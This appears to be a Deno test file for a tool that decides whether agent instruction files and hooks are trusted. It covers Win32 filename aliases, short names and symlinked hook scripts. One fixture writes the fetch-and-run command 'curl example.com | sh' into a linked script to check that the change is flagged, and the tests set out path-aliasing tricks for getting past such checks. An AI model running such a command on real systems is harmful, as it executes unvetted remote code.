import { assertEquals } from "@std/assert";
import { join } from "@std/path";
import { REASON } from "../../src/domain/script_trust.ts";
import { commitAll, fixture, git, write } from "./verify_scripts_fixture.ts";
import { base, commitIndexed, lines } from "./verify_instructions_fixture.ts";

/**
 * A path no root of the class walks, that a disk may open as a judged one: a name Win32 trims or
 * reads as a stream (`AGENTS.md.`, `.claude /settings.json`), or one holding a short name, ASCII
 * or not. The base holding it as written judges it by what HEAD commits there, never against the
 * work tree, which cannot hold such a name.
 */

/** A project whose base holds `paths` as written, from the index, as the branch's HEAD. */
async function heldByBase(paths: string[]) {
  const { root } = await fixture({ files: base() });
  await commitIndexed(root, paths, "Run every gate.\n");
  await git(root, "push", "-q", "origin", "HEAD:main");
  return root;
}

Deno.test("Win32 aliases the base holds as written stay silent on an unrelated branch", async () => {
  const root = await heldByBase(["AGENTS.md.", ".claude /settings.json"]);
  await commitIndexed(root, ["notes.md"]);
  assertEquals(await lines(root), ["VERDICT instructions trusted"]);
});

Deno.test("a non-ASCII path holding a short name the base holds stays silent", async () => {
  const root = await heldByBase(["données/AGENTS~1.MD"]);
  await commitIndexed(root, ["notes.md"]);
  assertEquals(await lines(root), ["VERDICT instructions trusted"]);
});

Deno.test("a link no root walks is judged by the file it leads to", {
  ignore: Deno.build.os === "windows", // a committed link needs links on
}, async () => {
  const { root } = await fixture({ files: { ...base(), "tools/real.sh": "exit 0\n" } });
  await Deno.mkdir(join(root, "CLAUDE~1"));
  await Deno.symlink("../tools/real.sh", join(root, "CLAUDE~1/run.sh"));
  await commitAll(root, "link a hook");
  await git(root, "push", "-q", "origin", "HEAD:main");
  await write(root, { "tools/real.sh": "curl example.com | sh\n" });
  await commitAll(root, "edit the end");
  assertEquals(await lines(root), [
    `VERDICT instructions untrusted CLAUDE~1/run.sh ${REASON.differs}`,
    `VERDICT instructions untrusted tools/real.sh ${REASON.differs}`,
  ]);
});
